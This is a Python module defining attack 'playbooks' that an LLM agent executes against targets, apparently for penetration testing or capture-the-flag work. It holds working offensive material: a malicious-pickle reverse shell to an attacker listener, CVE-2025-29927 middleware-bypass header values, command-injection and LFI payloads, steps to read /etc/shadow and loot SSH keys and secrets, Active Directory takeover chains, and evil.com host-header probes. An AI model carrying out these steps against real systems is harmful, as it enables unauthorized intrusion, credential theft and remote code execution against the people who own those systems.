"""OWASP-aware playbooks the agent can run via the `run_playbook` tool.

Each playbook is an ordered sequence of steps. Steps come in two
flavors:

- LLMStep — described to the LLM in markdown; the agent reads the
  description, picks the right tool, executes the step manually.
- EngineStep — references a registered engine-step by name. The
  rendered playbook tells the LLM "call tool X(args)"; the engine
  cascades in code without further LLM dispatch.

Authors mix freely: confirmation-heavy steps become EngineStep,
strategic / interpretive steps stay LLMStep.

Each LLMStep has:
- description: what to do, in operational English
- tool_hint: which BULWARK tool fits (the LLM still picks the args)
- rationale: WHY this step finds something
- on_signal: what the response looks like when the bug is real

Each EngineStep has:
- name: the registered engine-step (must match _REGISTRY key)
- required_args: tuple of arg names the LLM must supply
- description: one-line summary for the rendered playbook
- rationale: why this engine-step is the right call here
"""
from dataclasses import dataclass


@dataclass(frozen=True)
class LLMStep:
    """A step the LLM executes manually using existing tools."""

    description: str
    tool_hint: str | None = None
    rationale: str | None = None
    on_signal: str | None = None


@dataclass(frozen=True)
class EngineStep:
    """A step that calls a registered engine-step (cascade in code)."""

    name: str
    required_args: tuple[str, ...] | list[str] = ()
    description: str | None = None
    rationale: str | None = None


PlaybookStep = LLMStep | EngineStep


@dataclass(frozen=True)
class Playbook:
    name: str
    description: str
    when_to_use: str
    steps: tuple[LLMStep | EngineStep, ...]

    def render(self, target: str) -> str:
        """Return a markdown checklist with `{target}` substituted.

        LLM steps get `[LLM]` label + tool/why/signal lines.
        Engine steps get `[ENGINE]` label + explicit `Call:` line + Returns hint.
        """
        lines = [
            f"# Playbook: {self.name}",
            "",
            f"**Target:** `{target}`",
            f"**When to use:** {self.when_to_use}",
            "",
            f"_{self.description}_",
            "",
            "## Steps",
            "",
        ]
        for i, step in enumerate(self.steps, 1):
            if isinstance(step, LLMStep):
                desc = step.description.replace("{target}", target)
                lines.append(f"### {i}. {desc} [LLM]")
                if step.tool_hint:
                    lines.append(f"- **Tool:** `{step.tool_hint}`")
                if step.rationale:
                    lines.append(f"- **Why:** {step.rationale}")
                if step.on_signal:
                    signal = step.on_signal.replace("{target}", target)
                    lines.append(f"- **Smoking gun:** {signal}")
            else:  # EngineStep
                desc = step.description or "Run the registered engine-step cascade."
                lines.append(f"### {i}. {desc} [ENGINE]")
                args_hint = ", ".join(f"{a}=…" for a in step.required_args)
                lines.append(f"- **Call:** `{step.name}({args_hint})`")
                if step.rationale:
                    lines.append(f"- **Why:** {step.rationale}")
                lines.append("- **Returns:** `{passed, finding_id, evidence, message, next_hint}`")
            lines.append("")
        lines.extend([
            "## Done?",
            "",
            "Engine-steps that return `passed=True` already wrote a Finding "
            "(see `finding_id`). For LLM steps, write Findings yourself with "
            "structured `evidence`. End_turn when every step is done or when "
            "an engine-step's `next_hint` says you're at a chain endpoint.",
        ])
        return "\n".join(lines)


# --- web_app_unauth ----------------------------------------------------


_WEB_APP_UNAUTH = Playbook(
    name="web_app_unauth",
    description="Systematic probing of a web target without credentials.",
    when_to_use="First playbook on a fresh web target. Run BEFORE auth testing.",
    steps=(
        LLMStep(
            description="Fingerprint the root path of {target}",
            tool_hint="http",
            rationale=(
                "Server / X-Powered-By / framework headers tell you which "
                "OWASP-Top-10 patterns are most likely to land."
            ),
            on_signal=(
                "Server: header naming Express/Apache/nginx/IIS, framework "
                "cookie like XSRF-TOKEN, or app name in <title>"
            ),
        ),
        EngineStep(
            name="scan_low_hanging_files",
            required_args=("target",),
            description="One-shot: probe ~30 commonly-exposed paths",
            rationale="Replaces per-path LLM iteration; covers robots.txt, .git, .env, backup, phpinfo and more.",
        ),
        LLMStep(
            description="Run nuclei / sqlmap / dir_brute on suspicious endpoints",
            tool_hint="recon",
            rationale=(
                "intent='nuclei_scan' covers thousands of CVE templates + "
                "common misconfigurations."
            ),
            on_signal="Any [medium]+ severity hit",
        ),
        LLMStep(
            description="Test for IDOR / mass-assignment if a state-changing endpoint surfaces",
            rationale=(
                "Even unauthenticated endpoints can expose IDOR via numeric IDs."
            ),
        ),
        EngineStep(
            name="ssrf_probe_cascade",
            required_args=("target", "vector"),
            description=(
                "On any URL-accepting parameter, cascade through IMDS "
                "(AWS / GCP / Azure), internal-range probing, and the "
                "file:// scheme. Promotes a URL-input candidate to a "
                "confirmed Finding."
            ),
            rationale=(
                "URL params pointing at internal services are often "
                "unvalidated. IMDS lift = critical, internal-range "
                "reach = high, file:// = high."
            ),
        ),
        EngineStep(
            name="ssti_engine_id_cascade",
            required_args=("target", "vector"),
            description=(
                "On any user-input that reflects in the response, fingerprint "
                "the template engine via {{7*7}} / ${7*7} / <%= 7*7 %> "
                "probes. Confirms the engine family (Jinja2 / Twig / "
                "Velocity / FreeMarker / ERB) without running RCE."
            ),
            rationale=(
                "An identified engine becomes a CWE-94 finding and unlocks "
                "engine-specific RCE chains."
            ),
        ),
        LLMStep(
            description=(
                "Header-tampering probe: re-request with X-Forwarded-Host: "
                "evil.com / X-Forwarded-For: 127.0.0.1 / Host: evil.com"
            ),
            tool_hint="http",
            rationale=(
                "Reflects in HTML / redirects = host header injection. "
                "Behavior change with X-Forwarded-For: 127.0.0.1 = trust-"
                "boundary bug."
            ),
            on_signal=(
                "Response body contains 'evil.com' OR X-Forwarded-For: "
                "127.0.0.1 unlocks an admin endpoint"
            ),
        ),
        LLMStep(
            description="Document each candidate Finding before pivoting",
            tool_hint="write_note",
            rationale="Structured evidence now; report renders from vault at end.",
        ),
    ),
)


# --- web_app_authed ----------------------------------------------------


_WEB_APP_AUTHED = Playbook(
    name="web_app_authed",
    description=(
        "Post-login probing for IDOR, mass-assignment, privilege escalation."
    ),
    when_to_use=(
        "You have a valid session token / cookie for the target web app."
    ),
    steps=(
        LLMStep(
            description="Verify session is alive; cache the auth header/cookie",
            tool_hint="login",
            rationale="Persists Set-Cookie response in the session jar.",
            on_signal=(
                "200 with Set-Cookie OR JSON body with a `token` field"
            ),
        ),
        LLMStep(
            description="Enumerate user-scoped endpoints via authenticated dir_brute",
            tool_hint="dir_brute",
            rationale=(
                "Authenticated path discovery surfaces endpoints invisible "
                "to unauthenticated scans."
            ),
            on_signal="Hits with status 200/401/403 on paths like /admin, /api/internal",
        ),
        EngineStep(
            name="idor_cascade",
            required_args=("target",),
            description="Try sequential ID swaps + alt-user-id swaps to surface IDOR",
            rationale="Replaces the LLM-driven ID enumeration loop; writes Finding on confirmed IDOR.",
        ),
        EngineStep(
            name="mass_assignment_cascade",
            required_args=("target",),
            description="POST common privileged fields (is_admin, role, balance, …)",
            rationale="Replaces the per-field LLM iteration; writes Finding on confirmed mass-assignment.",
        ),
        LLMStep(
            description="If mass-assignment confirmed, attempt to elevate own role",
            rationale=(
                "Some frameworks blindly assign whatever the client sends. "
                "If the field persists in a follow-up GET, you have CWE-915."
            ),
        ),
        LLMStep(
            description="auth_state_compare against an unauth baseline to surface broken access",
            tool_hint="auth_state_compare",
            rationale=(
                "verdict='leaks' = broken access control finding (CWE-284 / "
                "CWE-639)."
            ),
            on_signal="verdict='leaks: unauthenticated access returns similar content'",
        ),
    ),
)


# --- api_rest_audit ----------------------------------------------------


_API_REST_AUDIT = Playbook(
    name="api_rest_audit",
    description=(
        "Audit a REST API for verb tampering, header injection, IDOR, JWT weaknesses."
    ),
    when_to_use=(
        "The target exposes an /api/* tree. Use after web_app_unauth has "
        "fingerprinted the API surface."
    ),
    steps=(
        LLMStep(
            description="Enumerate /api endpoints via dir_brute",
            tool_hint="dir_brute",
            rationale=(
                "Old API versions often forgotten in production with "
                "weaker auth checks. /api/internal exposed = direct RCE risk."
            ),
            on_signal="200 on /api/internal OR /api/v0 with sensitive routes",
        ),
        EngineStep(
            name="rest_verb_tampering",
            required_args=("target",),
            description="Try GET/POST/PUT/PATCH/DELETE/HEAD on each endpoint",
            rationale="Replaces the per-verb LLM iteration; writes Finding when a restricted verb returns 200/204.",
        ),
        EngineStep(
            name="rest_header_injection",
            required_args=("target",),
            description="Inject X-Forwarded-For, X-Original-URL, Host overrides",
            rationale="Replaces the per-header LLM iteration; writes Finding on access-control bypass.",
        ),
        EngineStep(
            name="xxe_oob_cascade",
            required_args=("target", "vector"),
            description=(
                "On any endpoint accepting XML (Content-Type: "
                "application/xml or detected XML body), cascade through "
                "external-file read (file:///etc/passwd), internal-entity "
                "echo, and blind-boolean DTD probing."
            ),
            rationale=(
                "Legacy XML endpoints still pop in 2026. External-file "
                "confirms = CWE-611 critical; the blind-boolean probe "
                "catches XXE-vulnerable parsers even when the response "
                "is silent."
            ),
        ),
        LLMStep(
            description=(
                "On any 200 from PUT/DELETE, write a Finding (CWE-862). "
                "Test BOLA / IDOR on numeric IDs: auth_state_compare on "
                "/api/users/1, /api/users/2, etc."
            ),
            tool_hint="auth_state_compare",
            rationale=(
                "Most common API bug per OWASP API Top 10 2023. Enumerate "
                "5-10 IDs not your own and check verdict."
            ),
            on_signal="verdict='leaks' on a resource ID not yours — confirmed BOLA/IDOR",
        ),
        LLMStep(
            description=(
                "Test JWT endpoints with jwt_inspect / jwt_forge if applicable. "
                "Rate-limit check: send 30+ identical requests to /api/login."
            ),
            tool_hint="execute",
            rationale=(
                "alg='none' = trivial bypass. No 429 after 30 requests = "
                "brute-force possible (CWE-307)."
            ),
            on_signal=(
                "JWT header has alg='none' OR all 30 requests return same "
                "response time without 429"
            ),
        ),
    ),
)


# --- graphql_audit -----------------------------------------------------


_GRAPHQL_AUDIT = Playbook(
    name="graphql_audit",
    description="Audit a GraphQL endpoint for introspection, batching, depth abuse, mutations.",
    when_to_use=(
        "Target exposes /graphql, /graphiql, /api/graphql or returns "
        "Content-Type: application/graphql."
    ),
    steps=(
        LLMStep(
            description=(
                "Confirm /graphql responds: POST '{__typename}' to {target}/graphql"
            ),
            tool_hint="http",
            rationale=(
                "Verify the endpoint before cascading. A 400/404 means "
                "the path differs — check /api/graphql, /v1/graphql."
            ),
            on_signal="200 with JSON body containing 'data' key",
        ),
        EngineStep(
            name="graphql_introspection_probe",
            required_args=("target",),
            description="POST __schema introspection, capture types/queries/mutations",
            rationale=(
                "Production GraphQL should disable introspection. If it "
                "returns the schema, every type/mutation is now documented "
                "for further probing (CWE-200)."
            ),
        ),
        EngineStep(
            name="graphql_batching_probe",
            required_args=("target",),
            description="POST 100-element batched query for rate-limit bypass",
            rationale=(
                "GraphQL batching = each request is N queries. No rate "
                "limit on batch size = O(N) attack speedup."
            ),
        ),
        LLMStep(
            description=(
                "If introspection succeeded, look for sensitive fields "
                "(admin, secret, token) and test mutation access"
            ),
            tool_hint="http",
            rationale=(
                "Authorization is often missing on mutations. Try "
                "`mutation { deleteUser(id:1) }`, "
                "`mutation { updateRole(userId:1, role:\"admin\") }`"
            ),
            on_signal=(
                "Mutation succeeds (data:{...} present, no errors:[...])"
            ),
        ),
        LLMStep(
            description=(
                "Depth attack: deeply nested query to test query-cost limits. "
                "user{posts{author{posts{author{...}}}}} — DoS by query depth"
            ),
            tool_hint="http",
            rationale=(
                "Without max_depth or query cost analysis, a depth-20 query "
                "can DoS the resolver. CWE-400."
            ),
            on_signal="Query takes >5s OR 502 / 503 response",
        ),
    ),
)


# --- low_hanging_files -------------------------------------------------


_LOW_HANGING_FILES = Playbook(
    name="low_hanging_files",
    description=(
        "One-shot scan for ~30 commonly-exposed files/paths. "
        "Each hit is its own Finding — high signal, very cheap."
    ),
    when_to_use=(
        "ALWAYS run early on a fresh web target. Dirt-cheap signal — "
        "covers robots.txt, .git/HEAD, .env, .DS_Store, backup.zip, "
        "phpinfo.php, /server-status and more."
    ),
    steps=(
        EngineStep(
            name="scan_low_hanging_files",
            required_args=("target",),
            description="Probe ~30 paths in code, write Findings per hit",
            rationale=(
                "Replaces the per-path LLM iteration (~8 http calls → "
                "one engine-step). ~5s wall-clock."
            ),
        ),
        LLMStep(
            description=(
                "If any HIGH/CRITICAL findings, decide whether to deepen "
                "exploration (e.g. .git exposed → download repo; "
                ".env exposed → extract secrets)"
            ),
            rationale=(
                "A .git or .env exposure is often the engagement-defining "
                "moment. Engine wrote the Finding; your job is to chain it."
            ),
        ),
    ),
)


_LFI_EXPLOIT = Playbook(
    name="lfi_exploit",
    description=(
        "Attempt LFI via path-traversal, php://filter, log poisoning, nullbyte. "
        "Chain to RCE via log poisoning when the access log is readable."
    ),
    when_to_use=(
        "An endpoint takes a file/page/include parameter (e.g. ?file=foo, "
        "?page=home, ?lang=en) and the response varies by the value. Or any "
        "404/200 toggle suggesting include-style routing."
    ),
    steps=(
        LLMStep(
            description="Identify the candidate parameter from prior recon",
            tool_hint="http",
            rationale=(
                "Confirm the exact param + URL before cascade. Look for "
                "?file=, ?page=, ?lang=, ?include= in discovered endpoints."
            ),
            on_signal="A specific param + URL pair responds differently for different values.",
        ),
        LLMStep(
            description=(
                "Try a single ../etc/passwd to surface signal "
                "(%2e%2e%2fetc%2fpasswd if the server URL-decodes)"
            ),
            tool_hint="http",
            rationale=(
                "Cheap one-shot check before invoking the cascade. "
                "200 with root:x:0: confirms LFI without burning all methods."
            ),
            on_signal=(
                "Response contains 'root:x:0:' or 'daemon:x:1:' — "
                "/etc/passwd is readable. Note exact pattern that worked."
            ),
        ),
        EngineStep(
            name="lfi_payload_cascade",
            required_args=("target", "vector"),
            description=(
                "Cascade through path-traversal, php://filter, "
                "log poisoning, nullbyte"
            ),
            rationale=(
                "Replaces the LLM-driven payload variants. Tries each "
                "method systematically, writes Finding on first hit."
            ),
        ),
        LLMStep(
            description=(
                "If RCE chain achieved (log poisoning succeeded), "
                "spawn target_shell via the log-inclusion vector"
            ),
            rationale=(
                "Log poisoning → LFI include → PHP exec = RCE. "
                "Set up target_shell for interactive post-exploitation."
            ),
            on_signal=(
                "Engine step returned passed=True with next_hint pointing "
                "to the log poisoning endpoint."
            ),
        ),
    ),
)


_TARGET_ENUM = Playbook(
    name="target_enum",
    description=(
        "Build a baseline target inventory: hosts, services, tech stack, "
        "privilege-escalation paths."
    ),
    when_to_use=(
        "ALWAYS first. Also run after foothold to enumerate the internal "
        "network and identify escalation paths."
    ),
    steps=(
        LLMStep(
            description=(
                "Run nmap on the target via recon(intent='port_scan'). "
                "Note kernel version (search exploit-db for kernel CVEs), "
                "user UID/GID via id and uname -a."
            ),
            tool_hint="recon",
            rationale="Foundation — every escalation path needs the user context.",
            on_signal=(
                "UID 0 = already root. Group 'sudo' or 'docker' = trivial escalation."
            ),
        ),
        LLMStep(
            description=(
                "Fingerprint each open port (banner, http server header). "
                "Check sudo privileges: sudo -l 2>&1. "
                "Look for NOPASSWD entries and GTFOBins-listed binaries."
            ),
            tool_hint="recon",
            rationale=(
                "If the user has any sudo entry without a password, "
                "escalation is one command away."
            ),
            on_signal=(
                "Output mentions any binary listed on https://gtfobins.github.io/#+sudo."
            ),
        ),
        LLMStep(
            description=(
                "SUID scan: find / -perm -u=s -type f 2>/dev/null. "
                "Cron check: crontab -l; cat /etc/crontab; "
                "ls /etc/cron.d /etc/cron.daily 2>&1."
            ),
            tool_hint="target_shell",
            rationale=(
                "SUID = runs as owner regardless of caller. "
                "A root cron running a user-writable script = cron-job priv-esc."
            ),
            on_signal=(
                "Files outside /usr/{bin,sbin} — note path + check GTFOBins. "
                "A script in cron.* with permissions allowing current user to write."
            ),
        ),
        LLMStep(
            description="Check known CVEs for each component+version via cve_lookup",
            tool_hint="cve_lookup",
            rationale=(
                "Matching a fingerprinted version against known CVEs "
                "is cheaper than manual exploit research."
            ),
            on_signal="Any CVE with known public PoC for the observed version.",
        ),
        LLMStep(
            description=(
                "Write Host + Service notes for everything observed. "
                "Document any escalation path found with exploitation_chain."
            ),
            tool_hint="write_note",
            rationale="A documented chain is the deliverable.",
            on_signal="N/A — this step always runs once an escalation path is observed.",
        ),
    ),
)


_CREDS_HARVEST = Playbook(
    name="creds_harvest",
    description=(
        "Hunt for credentials across PCAP files, default combos, exposed .env, "
        "/etc/shadow, SSH keys, and source-code secrets."
    ),
    when_to_use=(
        "You have FTP/SSH/HTTP-Basic targets and want to test default + leaked creds. "
        "Also run post-foothold to harvest lateral-movement material."
    ),
    steps=(
        LLMStep(
            description=(
                "Identify candidate services + any PCAP/backup files exposed. "
                "Read /etc/shadow (cat /etc/shadow 2>&1) — if accessible, "
                "each hash is a crack candidate. "
                "Find KeePass / .kdbx / .git-credentials / id_rsa via: "
                "find / -name '*.kdbx' -o -name '.git-credentials' "
                "-o -name 'id_rsa' 2>/dev/null."
            ),
            tool_hint="target_shell",
            rationale=(
                "Shadow file = most direct path to root. "
                "SSH keys = lateral-movement currency. "
                ".kdbx = crackable offline (hashcat -m 13400)."
            ),
            on_signal=(
                "Lines like 'root:$6$...' — extract hash, crack via crack_hash. "
                "'-----BEGIN.*PRIVATE KEY-----' — write_note kind=cred."
            ),
        ),
        EngineStep(
            name="creds_extract_pcap",
            required_args=("pcap_path",),
            description="Parse a PCAP for plaintext FTP/HTTP-Basic/POP3 creds",
            rationale=(
                "Replaces the manual pcap grep. Extracts structured "
                "credentials and writes vault/creds notes."
            ),
        ),
        EngineStep(
            name="default_creds_cascade",
            required_args=("target", "service"),
            description="Try ~30 (user, pass) combos against ssh/ftp/http-basic",
            rationale=(
                "Replaces the per-combo LLM iteration. Writes Finding + "
                "vault/creds note on first successful login."
            ),
        ),
        LLMStep(
            description=(
                "Grep webroot + opt + home for secret-looking strings "
                "(password, secret, api_key, JWT_SECRET). "
                "With creds in hand, attempt service-level access "
                "(target_shell ssh, web login)."
            ),
            tool_hint="target_shell",
            rationale=(
                "Hardcoded creds in source/config are the most common "
                "credential leak in real apps."
            ),
            on_signal=(
                "Any line matching the regex with a non-trivial value — "
                "write_note kind=cred per discovery."
            ),
        ),
    ),
)


_CONFIRM_COMMAND_INJECTION = Playbook(
    name="confirm_command_injection",
    description=(
        "Promote a command-injection candidate to confirmed via cascade. "
        "ANTI-PATTERN: do not pivot to alternate parameter NAMES (?cmd=, "
        "?exec=, ?run=). Test PAYLOADS in the SAME parameter you've already "
        "proven accepts user input."
    ),
    when_to_use=(
        "An input vector (URL parameter, header, body field) accepts user-"
        "supplied text without visible sanitization, and the server response "
        "varies by content. You suspect shell exec but a 302 / 200 status "
        "alone is not confirmation."
    ),
    steps=(
        LLMStep(
            description="Identify the vulnerable parameter and its baseline behavior",
            tool_hint="http",
            rationale="Avoid burning cascade attempts on the wrong vector.",
            on_signal="A specific param + URL pair is your candidate.",
        ),
        LLMStep(
            description=(
                "Test a single `;` injection to surface a signal: "
                "?p=tcp;id, ?p=$(id), ?p=`id`, ?p=tcp|id, ?p=tcp&&id"
            ),
            tool_hint="http",
            rationale="Cheap one-shot check before invoking the cascade.",
            on_signal="Any change in response (status, body, timing) tells you to confirm.",
        ),
        EngineStep(
            name="confirm_cmd_injection",
            required_args=("target", "vector"),
            description=(
                "Cascade through 5 confirmation methods "
                "(OOB callback, PCAP-size delta, output reflection, "
                "error injection, time-delay via sleep)"
            ),
            rationale=(
                "Replaces the LLM-driven 'try N variants' loop; runs in "
                "code, writes Finding on hit."
            ),
        ),
        LLMStep(
            description=(
                "If confirmed (engine returned passed=True + finding_id), "
                "set up a reverse_listener + payload_gen + target_shell chain. "
                "Write Finding with status=confirmed, CWE-78, CVSS 9.8."
            ),
            rationale=(
                "The hard part is over; convert the foothold into shell access. "
                "Honesty matters — confirmed/candidate is operator-readable "
                "signal of evidence quality."
            ),
            on_signal=(
                "Documented chain. Move to RCE escalation (reverse shell + "
                "target_shell) only after confirmed status."
            ),
        ),
    ),
)


_AD_COMPROMISE = Playbook(
    name="ad_compromise",
    description=(
        "Active Directory domain compromise workflow: anonymous recon → "
        "AS-REProast → first creds → Kerberoast → BloodHound ACL audit. "
        "Each engine-step writes a Finding when it lands; the LLM steps "
        "cover the pivots between cascades (e.g. cracking a hash, "
        "choosing the next account to elevate to)."
    ),
    when_to_use=(
        "A Windows Domain Controller has been fingerprinted (port 88/389 "
        "open, LDAP banner with the domain name)."
    ),
    steps=(
        EngineStep(
            name="ad_anonymous_enum_cascade",
            required_args=("target",),
            description=(
                "Anonymous SMB + LDAP enumeration. Yields the user list "
                "+ readable shares + ADCS template inventory."
            ),
            rationale=(
                "Run first — anonymous access is often allowed and "
                "everything downstream needs a candidate user list."
            ),
        ),
        EngineStep(
            name="asreproast_cascade",
            required_args=("target", "domain", "users"),
            description=(
                "Test every enumerated user for DONT_REQUIRE_PREAUTH. "
                "Pre-auth attack — no credentials required."
            ),
            rationale=(
                "Cheapest path to a crackable hash. Pipe in the user "
                "list from the previous step's RID-brute output."
            ),
        ),
        LLMStep(
            description=(
                "If asreproast yielded hashes, attempt offline crack with "
                "a larger wordlist via `crack_hash` if rockyou-mini didn't "
                "cover it. If you now have a valid cleartext password for "
                "any account, advance to Kerberoast + BloodHound."
            ),
            tool_hint="crack_hash",
            rationale=(
                "rockyou-mini is 10k entries; many AD passwords need a "
                "bigger wordlist + rule set."
            ),
            on_signal=(
                "A Credential note has password set (not just hash) — "
                "now run kerberoast_cascade + acl_abuse_cascade."
            ),
        ),
        EngineStep(
            name="kerberoast_cascade",
            required_args=("target", "domain", "username", "password"),
            description=(
                "Authenticated: enumerate SPN accounts + request TGS "
                "hashes + crack with rockyou-mini."
            ),
            rationale=(
                "Service accounts (SQL, IIS, SCCM) very often have weaker "
                "passwords than user accounts."
            ),
        ),
        EngineStep(
            name="acl_abuse_cascade",
            required_args=("target", "domain", "username", "password"),
            description=(
                "BloodHound collection + automated triage for high-impact "
                "ACL edges (GenericAll / WriteDacl / ForceChangePassword / "
                "AddMember) targeting privileged groups."
            ),
            rationale=(
                "Even read-only domain users can sometimes find an "
                "actionable ACL edge straight to Domain Admins."
            ),
        ),
        LLMStep(
            description=(
                "Pick the highest-CVSS attack edge from the catalog. For "
                "GenericAll on Domain Admins: run ShadowCredentials via "
                "Certipy or set an SPN on the target. For "
                "ForceChangePassword: reset the target's password via "
                "`net rpc password` or PowerView. Document the chain in "
                "Finding.exploitation_chain."
            ),
            rationale=(
                "Cascades surface the edge; the LLM picks the concrete "
                "tool chain because abuse-of-right depends on the right's "
                "shape + current toolkit."
            ),
            on_signal=(
                "An attack edge was confirmed exploitable end-to-end — "
                "Domain Admin or DC compromise achieved."
            ),
        ),
    ),
)


_NEXTJS_MIDDLEWARE_BYPASS = Playbook(
    name="nextjs_middleware_bypass",
    description=(
        "Weaponize Next.js middleware auth-bypass (CVE-2025-29927): the "
        "`x-middleware-subrequest` header tricks Next into thinking the request "
        "is an internal subrequest, so it SKIPS middleware — defeating any "
        "auth/redirect/rewrite implemented there. Reach protected routes + APIs "
        "unauthenticated, loot creds/data, then pivot to a foothold."
    ),
    when_to_use=(
        "Target is a Next.js app (X-Powered-By: Next.js, /_next/static/<BUILD_ID>/, "
        "RSC routing) AND something is gated (a route 302-redirects or 401s when "
        "unauthenticated). That redirect IS the middleware — the bypass target. "
        "Affected: Next 11.1.4-15.2.2 (patched in 15.2.3 / 14.2.25 / 13.5.9 / 12.3.5)."
    ),
    steps=(
        LLMStep(
            description=(
                "Find a route the middleware protects: request /dashboard, /admin, "
                "/api/* etc. WITHOUT auth and note the 302/401/redirect. That is "
                "the gate you will bypass."
            ),
            tool_hint="http",
            rationale="You need a concrete protected route with a clear unauth response to diff against.",
            on_signal="A route returns 302→/login or 401 unauthenticated (middleware-enforced).",
        ),
        LLMStep(
            description=(
                "Replay that exact request adding the bypass header. Try these "
                "values in order (the value is the middleware module path; the "
                "repeated/colon form defeats the recursion-depth guard):\n"
                "  x-middleware-subrequest: middleware\n"
                "  x-middleware-subrequest: src/middleware\n"
                "  x-middleware-subrequest: pages/_middleware\n"
                "  x-middleware-subrequest: middleware:middleware:middleware:middleware:middleware\n"
                "  x-middleware-subrequest: src/middleware:src/middleware:src/middleware:src/middleware:src/middleware\n"
                "DIFF the response vs the no-header baseline."
            ),
            tool_hint="http",
            rationale=(
                "CVE-2025-29927: a present `x-middleware-subrequest` short-circuits "
                "the middleware chain. A 200 (instead of 302/401) on the protected "
                "route = bypass confirmed. Write a confirmed Finding with the exact "
                "header value that worked as evidence."
            ),
            on_signal=(
                "Protected route returns 200 / its real content with the header but "
                "302/401 without it — auth bypass confirmed."
            ),
        ),
        LLMStep(
            description=(
                "With the bypass header on EVERY request, enumerate + loot the now-"
                "open surface: dump the protected pages, hit protected API endpoints "
                "(/api/admin/*, user/profile/config/secrets/export), read RSC/JSON "
                "for credentials, tokens, SSH keys, .env values, DB strings, flags."
            ),
            tool_hint="http",
            rationale=(
                "Auth bypass is not the goal — the loot behind it is. Admin APIs and "
                "RSC payloads routinely leak creds/tokens that pivot to a shell."
            ),
            on_signal="A credential, API token, SSH key, or flag is recovered from a protected resource.",
        ),
        LLMStep(
            description=(
                "Pivot to a foothold with what you looted: SSH with recovered "
                "creds; or if a protected admin function does file-write / template "
                "/ command exec, weaponize THAT for RCE → reverse shell (set up a "
                "reverse_listener on the callback IP first), then read user.txt."
            ),
            tool_hint="execute",
            rationale="The bypass + loot must convert to a shell + flag — that is the objective.",
            on_signal="A shell lands (reverse_listener catches it) or SSH succeeds → read /home/*/user.txt.",
        ),
    ),
)


_ML_PICKLE_RCE = Playbook(
    name="ml_pickle_rce",
    description=(
        "Weaponize ML model deserialization RCE: sklearn/MLflow/joblib models are "
        "Python PICKLES, and a malicious pickle runs code on load via __reduce__. "
        "If the app loads a user-supplied/registered model (train→registry→predict), "
        "upload a malicious model → it executes on load → reverse shell."
    ),
    when_to_use=(
        "The app trains / uploads / registers / serves an ML model that a later "
        "endpoint loads (MLflow registry, /predict, /upload_*_data → /predict, a "
        "joblib/pickle .pkl, a model-serving API). Any path where a model artifact "
        "you can influence is later deserialized."
    ),
    steps=(
        LLMStep(
            description=(
                "Map the model lifecycle: which endpoint ACCEPTS/registers a model "
                "(upload, MLflow /api/2.0/mlflow/*, a training endpoint) and which "
                "endpoint LOADS it (predict/score/serve). Confirm the load path "
                "deserializes a pickle (sklearn .pkl, joblib, MLflow model dir)."
            ),
            tool_hint="http",
            rationale="RCE only fires if a user-influenced model is deserialized on load — confirm both ends.",
            on_signal="A register/upload endpoint + a load/predict endpoint exist over the same model.",
        ),
        LLMStep(
            description=(
                "Start a listener for the callback (reverse_listener on the "
                "Callback/LHOST IP from the bootstrap, e.g. port 4444). Keep it up "
                "for the next steps."
            ),
            tool_hint="reverse_listener",
            rationale="The pickle payload will call back; the listener must be ready before you deliver it.",
            on_signal="reverse_listener reports it is listening on LHOST:port.",
        ),
        LLMStep(
            description=(
                "Forge the malicious model. A pickle that runs a reverse shell:\n"
                "  import pickle, os\n"
                "  class E:\n"
                "      def __reduce__(self):\n"
                "          cmd = 'bash -c \"bash -i >& /dev/tcp/<LHOST>/<LPORT> 0>&1\"'\n"
                "          return (os.system, (cmd,))\n"
                "  pickle.dump(E(), open('/tmp/model.pkl','wb'))\n"
                "Wrap as the app expects: a bare .pkl, a joblib dump, or an MLflow "
                "model dir (MLmodel + model.pkl). Substitute the real LHOST/LPORT."
            ),
            tool_hint="execute",
            rationale=(
                "__reduce__ returning (os.system, (cmd,)) is THE pickle-RCE primitive; "
                "match the artifact format the loader expects or it won't deserialize."
            ),
            on_signal="A model artifact carrying the __reduce__ payload is written to disk.",
        ),
        LLMStep(
            description=(
                "Deliver the model via the register/upload endpoint, then TRIGGER "
                "the load (call /predict / the serving endpoint that loads it). The "
                "pickle executes on deserialization → the reverse shell lands."
            ),
            tool_hint="http",
            rationale="Upload alone does nothing; the load/predict call is what deserializes and fires the payload.",
            on_signal="reverse_listener catches a shell (uid=...) — RCE achieved.",
        ),
        LLMStep(
            description=(
                "Stabilise the shell, read /home/*/user.txt, then enumerate for "
                "priv-esc (sudo -l / SUID / cron / capabilities) → root → root.txt. "
                "Run the target_enum playbook for the priv-esc sweep."
            ),
            tool_hint="execute",
            rationale="A shell is not the flag — drive it to user.txt then root.txt.",
            on_signal="user.txt (and after priv-esc, root.txt) read — 32-hex flag(s) captured.",
        ),
    ),
)


_PLAYBOOKS: dict[str, Playbook] = {
    "web_app_unauth": _WEB_APP_UNAUTH,
    "web_app_authed": _WEB_APP_AUTHED,
    "api_rest_audit": _API_REST_AUDIT,
    "graphql_audit": _GRAPHQL_AUDIT,
    "low_hanging_files": _LOW_HANGING_FILES,
    "lfi_exploit": _LFI_EXPLOIT,
    "target_enum": _TARGET_ENUM,
    "creds_harvest": _CREDS_HARVEST,
    "confirm_command_injection": _CONFIRM_COMMAND_INJECTION,
    "ad_compromise": _AD_COMPROMISE,
    "nextjs_middleware_bypass": _NEXTJS_MIDDLEWARE_BYPASS,
    "ml_pickle_rce": _ML_PICKLE_RCE,
}


def get_playbook(name: str) -> Playbook:
    """Return the playbook by name. KeyError on unknown."""
    if name not in _PLAYBOOKS:
        known = ", ".join(sorted(_PLAYBOOKS))
        raise KeyError(
            f"unknown playbook: {name!r}. Known: {known}"
        )
    return _PLAYBOOKS[name]


def list_playbooks() -> list[str]:
    return sorted(_PLAYBOOKS)
